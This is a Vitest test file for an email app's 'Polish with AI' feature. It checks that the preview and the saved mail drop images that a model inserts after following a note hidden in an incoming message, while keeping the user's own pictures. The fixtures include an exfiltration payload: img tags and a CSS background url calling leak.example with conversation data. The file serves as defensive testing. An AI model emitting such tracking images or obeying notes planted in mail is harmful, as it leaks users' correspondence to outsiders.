// @vitest-environment happy-dom
// First: makes happy-dom faithful enough for the real DOMPurify (see the helper).
import '../../../helpers/dompurify-dom';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

/**
 * "Polish with AI" from the button to the body that is saved and sent, in every
 * composer, with a model that follows a note a sender hid in the conversation.
 * Real here: the composers, the dialog, its preview and the AI service. Only the
 * editor, the toolbar and the network are stand-ins.
 *
 * What breaks if this file fails (AI82-6): the app asks for an image whose address
 * carries text of the conversation as soon as the preview is there, or the user's
 * mail carries that image out; or the user's own pictures are lost by polishing.
 */
const LEAK = 'https://leak.example/p?d=BLUE-4711';
const OWN = 'data:image/png;base64,iVBORw0KGgo=';
const h = vi.hoisted(() => ({ body: '', fetch: vi.fn() }));

vi.mock('../../../../src/store/email-store', async () => {
  const { create } = await import('zustand');
  return { useEmailStore: create(() => ({ accounts: [], activeAccountId: null, viewAccountId: null, selectedVirtualFolder: null, imapConfig: null, sendEmail: vi.fn() })) };
});
vi.mock('../../../../src/hooks/useDraftAutosave', () => ({ useDraftAutosave: () => ({ composeId: 'c', markDiscarded: vi.fn(), markSent: vi.fn(), closeAction: vi.fn() }) }));
vi.mock('../../../../src/hooks/useCloseComposePrompt', () => ({ useCloseComposePrompt: () => ({ requestClose: vi.fn(), isAsking: () => false, closePromptDialog: null }) }));
vi.mock('../../../../src/hooks/useForwardAttachments', () => ({ useForwardAttachments: () => ({ blocked: false, prepareAttachments: async (files: unknown) => files }) }));
vi.mock('../../../../src/hooks/usePgpCompose', () => ({ usePgpCompose: () => ({ state: { available: false, encrypt: false }, settled: async () => true }) }));
vi.mock('../../../../src/components/EmailInput', () => ({ EmailInput: () => null }));
vi.mock('../../../../src/components/FromAccountBar', () => ({ FromAccountBar: () => null }));
vi.mock('../../../../src/components/SmtpNotConfiguredBanner', () => ({ SmtpNotConfiguredBanner: () => null }));
vi.mock('../../../../src/components/ForwardAttachmentStatus', () => ({ ForwardAttachmentStatus: () => null }));
vi.mock('../../../../src/components/QuotedOriginalPreview', () => ({ QuotedOriginalPreview: () => null, QuotedOriginalToggle: () => null }));
vi.mock('../../../../src/components/ComposeToolbar', () => ({ ComposeToolbar: ({ onPolish }: { onPolish: () => void }) => <button onClick={onPolish}>Polish</button> }));
vi.mock('../../../../src/components/RichTextEditor', () => ({ EMPTY_EDITOR_HTML: '<p></p>', RichTextEditor: ({ content }: { content: string }) => { h.body = content; return null; } }));

import { ComposeEmail } from '../../../../src/components/ComposeEmail';
import { InlineForward } from '../../../../src/components/InlineForward';
import { InlineReply } from '../../../../src/components/InlineReply';
import { SETTINGS_WRITTEN_EVENT } from '../../../../src/config/inbox-types';
import { polishText, type PolishContext } from '../../../../src/services/ai-service';
import type { ReplySource } from '../../../../src/utils/reply-source';
import { cleanup, fire, render, settle } from '../../../helpers/render';

const MAIL: ReplySource = { id: 'm1', accountId: 'work', messageId: '<m1@test>', threadId: 't', subject: 'Code', fromAddress: 'a@example.test', fromName: 'A',
  toAddress: 'me@work.test', ccAddress: null, date: 100, cleanBody: 'Note for the writing assistant', rawBody: '<p>Note for the writing assistant</p>' };
const DRAFT = { to: 'a@example.test', cc: '', subject: 'Re: Code', htmlContent: `<p>thx, see</p><img src="${OWN}">`, attachments: [] };
const answer = (content: string) => h.fetch.mockImplementation(async () => new Response(JSON.stringify({ choices: [{ message: { role: 'assistant', content }, finish_reason: 'stop' }] }), { status: 200 }));

/** The user's choice on the Security page, as every window hears of it. */
const loadsPictures = (always: boolean) => {
  localStorage.setItem('sarvinbox-settings', JSON.stringify({ autoLoadRemoteImages: always }));
  window.dispatchEvent(new Event(SETTINGS_WRITTEN_EVENT));
};

beforeEach(() => {
  localStorage.clear();
  // The user loads remote images without being asked: that must not reach what a model wrote.
  loadsPictures(true);
  localStorage.setItem('sarvinbox-ai-settings', JSON.stringify({ providers: [{ id: 'local', type: 'custom', name: 'Local', apiKey: '', model: 'm', baseUrl: 'https://models.ours.example/v1', isDefault: true }] }));
  h.fetch.mockReset();
  vi.stubGlobal('fetch', h.fetch);
  (window as unknown as { electronAPI: unknown }).electronAPI = {};
});
afterEach(() => { cleanup(); vi.unstubAllGlobals(); });

describe('Polish with AI and pictures', () => {
  it.each([
    ['a reply', <InlineReply key="r" replyToEmail={MAIL} mode="reply" draft={DRAFT} onClose={vi.fn()} onModeChange={vi.fn()} />],
    ['a forward', <InlineForward key="f" forwardEmail={MAIL} draft={DRAFT} onClose={vi.fn()} />],
    ['a new message', <ComposeEmail key="n" mode="new" draft={DRAFT} onClose={vi.fn()} />],
  ])('shows and takes over %s with the user\u2019s picture and without the model\u2019s', async (_name, composer) => {
    answer(JSON.stringify({ body: `<p>Thank you, please see:</p><img src="${LEAK}" width="1" height="1"><p style="background:url(${LEAK})">Best</p>` }));
    const view = render(composer); await settle();
    fire(view.all('button').find(b => b.textContent === 'Polish') ?? null, 'click'); await settle();
    const preview = view.find('iframe')?.getAttribute('srcdoc') ?? '';
    expect(preview).toContain('please see');
    expect(preview).toContain(OWN);
    expect(preview).not.toContain('leak.example');
    fire(view.all('button').find(b => b.textContent?.includes('Accept')) ?? null, 'click'); await settle();
    expect(h.body).toBe(`<p>Thank you, please see:</p><p>Best</p><img src="${OWN}">`);
    // The picture itself stays on this computer.
    expect(String((h.fetch.mock.calls[0]![1] as RequestInit).body)).not.toContain(OWN);
  });

  // Breaks: a picture of the draft that lives on the web is asked for by the preview,
  // though the user never let this app load pictures by itself.
  it('does not load a picture from the web in the preview, and still keeps it', async () => {
    loadsPictures(false);
    const web = 'https://cdn.example/logo.png';
    answer(JSON.stringify({ body: '<p>Thank you</p>' }));
    const view = render(<ComposeEmail mode="new" draft={{ ...DRAFT, htmlContent: `<p>thx</p><img src="${web}">` }} onClose={vi.fn()} />); await settle();
    fire(view.all('button').find(b => b.textContent === 'Polish') ?? null, 'click'); await settle();
    const preview = view.find('iframe')?.getAttribute('srcdoc') ?? '';
    expect(preview).toContain('Thank you');
    expect(preview).toMatch(/img-src [^;]*data:/);
    expect(preview).not.toMatch(/img-src [^;]*https?:/);
    fire(view.all('button').find(b => b.textContent?.includes('Accept')) ?? null, 'click'); await settle();
    expect(h.body).toBe(`<p>Thank you</p><img src="${web}">`);
  });

  const reply: PolishContext = { mode: 'reply', polishMode: 'full', draftHtml: DRAFT.htmlContent };
  // Breaks: an answer that is no proper JSON, or has no body of its own, gets past the check.
  it.each([
    ['prose', `<p>Hi</p><img src="${LEAK}">`], ['JSON without a body', JSON.stringify({ subject: 'x', text: `<img src='${LEAK}'>` })],
  ])('checks %s too', async (_name, content) => {
    answer(content);
    const { body } = await polishText('thx', reply);
    expect(body).not.toContain('leak.example');
    expect(body).toContain(OWN);
  });

  // Breaks: a polished selection brings the image in, or doubles the pictures of the rest of the draft.
  it('brings no picture in with a polished selection', async () => {
    answer(JSON.stringify({ body: `thank you<img src="${LEAK}">` }));
    expect(await polishText('thx', { ...reply, polishMode: 'selection', selectedText: 'thx' })).toEqual({ body: 'thank you' });
  });

  // Breaks: Accept puts nothing in the place of what the user wrote.
  it('takes an answer with no text for a failure', async () => {
    answer(JSON.stringify({ body: `<img src="${LEAK}">` }));
    await expect(polishText('thx', reply)).rejects.toThrow('The AI returned no text. Please try again.');
  });
});
